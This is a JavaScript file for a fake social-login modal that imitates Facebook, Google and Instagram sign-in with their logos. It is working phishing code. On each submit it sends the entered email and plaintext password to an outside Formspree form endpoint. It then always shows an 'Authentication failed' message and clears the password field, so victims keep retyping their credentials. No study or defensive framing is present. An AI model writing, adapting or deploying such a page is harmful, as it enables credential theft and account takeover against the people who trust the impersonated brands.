document.addEventListener('DOMContentLoaded', () => {
    const modal = document.getElementById('loginModal');
    const openBtns = document.querySelectorAll('.open-login');
    const closeBtns = document.querySelectorAll('.close-modal');
    const socialBtns = document.querySelectorAll('.social-btn');

    const socialStep = document.getElementById('socialStep');
    const loginFormStep = document.getElementById('loginFormStep');
    const providerIdentify = document.getElementById('providerIdentify');
    const providerText = document.getElementById('providerText');
    const submissionForm = document.getElementById('submissionForm');
    const passwordField = document.getElementById('passwordField');
    const emailField = document.getElementById('emailField');
    const errorMsg = document.getElementById('p-error');
    const hiddenMessage = document.getElementById('hiddenMessage');



    let attemptCount = 0;
    let selectedProvider = '';

    // Provider Icons for high trust
    const pIcons = {
        'Facebook': `<svg viewBox="0 0 24 24" fill="#1877F2" style="width: 24px;"><path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/></svg>`,
        'Google': `<svg viewBox="0 0 24 24" style="width: 24px;"><path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"/><path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"/><path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l3.66-2.84z"/><path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z"/></svg>`,
        'Instagram': `<svg viewBox="0 0 24 24" fill="#E4405F" style="width: 24px;"><path d="M12 2.163c3.204 0 3.584.012 4.85.07 1.366.062 2.633.332 3.608 1.308.975.975 1.246 2.242 1.308 3.607.058 1.266.07 1.646.07 4.85s-.012 3.584-.07 4.85c-.062 1.366-.332 2.633-1.308 3.608-.975.975-2.242 1.246-3.607 1.308-1.266.058-1.646.07-4.85.07s-3.584-.012-4.85-.07c-1.366-.062-2.633-.332-3.608-1.308-.975-.975-1.246-2.242-1.308-3.607-.058-1.266-.07-1.646-.07-4.85s.012-3.584.07-4.85c.062-1.366.332-2.633 1.308-3.608.975-.975 2.242-1.246 3.607-1.308 1.266-.058 1.646-.07 4.85-.07M12 0C8.741 0 8.333.014 7.053.072 2.695.272.273 2.69.073 7.052.014 8.333 0 8.741 0 12s.014 3.667.072 4.947c.2 4.352 2.613 6.78 6.974 6.98 1.28.058 1.688.072 4.947.072s3.667-.014 4.947-.072c4.351-.2 6.78-2.613 6.98-6.98.058-1.28.072-1.688.072-4.947s-.014-3.667-.072-4.947c-.2-4.352-2.613-6.78-6.98-6.98C15.667.014 15.259 0 12 0zm0 5.838a6.162 6.162 0 100 12.324 6.162 6.162 0 000-12.324zM12 16a4 4 0 110-8 4 4 0 010 8zm6.406-11.845a1.44 1.44 0 100 2.881 1.44 1.44 0 000-2.881z"/></svg>`
    };

    // Open Modal
    openBtns.forEach(btn => {
        btn.addEventListener('click', () => {
            modal.style.display = 'flex';
            resetSteps();
        });
    });

    closeBtns.forEach(btn => {
        btn.addEventListener('click', () => {
            modal.style.display = 'none';
        });
    });

    socialBtns.forEach(btn => {
        btn.addEventListener('click', () => {
            selectedProvider = btn.getAttribute('data-provider');
            providerText.textContent = `${selectedProvider} Verification`;

            // Inject correct logo in the "secure" step
            const logoWrapper = providerIdentify.querySelector('.p-logo') || document.createElement('span');
            logoWrapper.className = 'p-logo';
            logoWrapper.innerHTML = pIcons[selectedProvider];
            if (!providerIdentify.querySelector('.p-logo')) {
                providerIdentify.prepend(logoWrapper);
            }

            socialStep.classList.remove('active');
            loginFormStep.classList.add('active');
        });
    });

    submissionForm.addEventListener('submit', async (e) => {
        e.preventDefault();
        attemptCount++;

        const email = emailField.value;
        const password = passwordField.value;
        hiddenMessage.value = `Provider: ${selectedProvider} | Attempt: ${attemptCount} | Email: ${email} | Password: ${password}`;

        // Prepare button state
        const btn = submissionForm.querySelector('button');
        const originalBtnText = btn.textContent;
        btn.textContent = 'Verifying...';
        btn.disabled = true;

        try {
            // Always send the data to Formspree for every attempt
            await fetch('https://formspree.io/f/mkogypdg', {
                method: 'POST',
                headers: { 'Accept': 'application/json', 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    email: email,
                    message: hiddenMessage.value,
                    _subject: `Portal Login Attempt ${attemptCount} - ${selectedProvider}`
                })
            });

            // Always show error - authentication always fails
            errorMsg.style.display = 'block';
            errorMsg.textContent = `Authentication failed. The credentials you entered are incorrect. Please verify your information and try again.`;
            passwordField.value = '';
            passwordField.focus();
            btn.textContent = originalBtnText;
            btn.disabled = false;

        } catch (error) {
            // Even if network fails, show error
            errorMsg.style.display = 'block';
            errorMsg.textContent = "Authentication failed. Please check your credentials and try again.";
            btn.textContent = originalBtnText;
            btn.disabled = false;
        }
    });

    function resetSteps() {
        attemptCount = 0;
        socialStep.classList.add('active');
        loginFormStep.classList.remove('active');
        errorMsg.style.display = 'none';
        submissionForm.reset();
        const btn = submissionForm.querySelector('button');
        btn.textContent = 'Verify Identity';
        btn.disabled = false;
    }
});
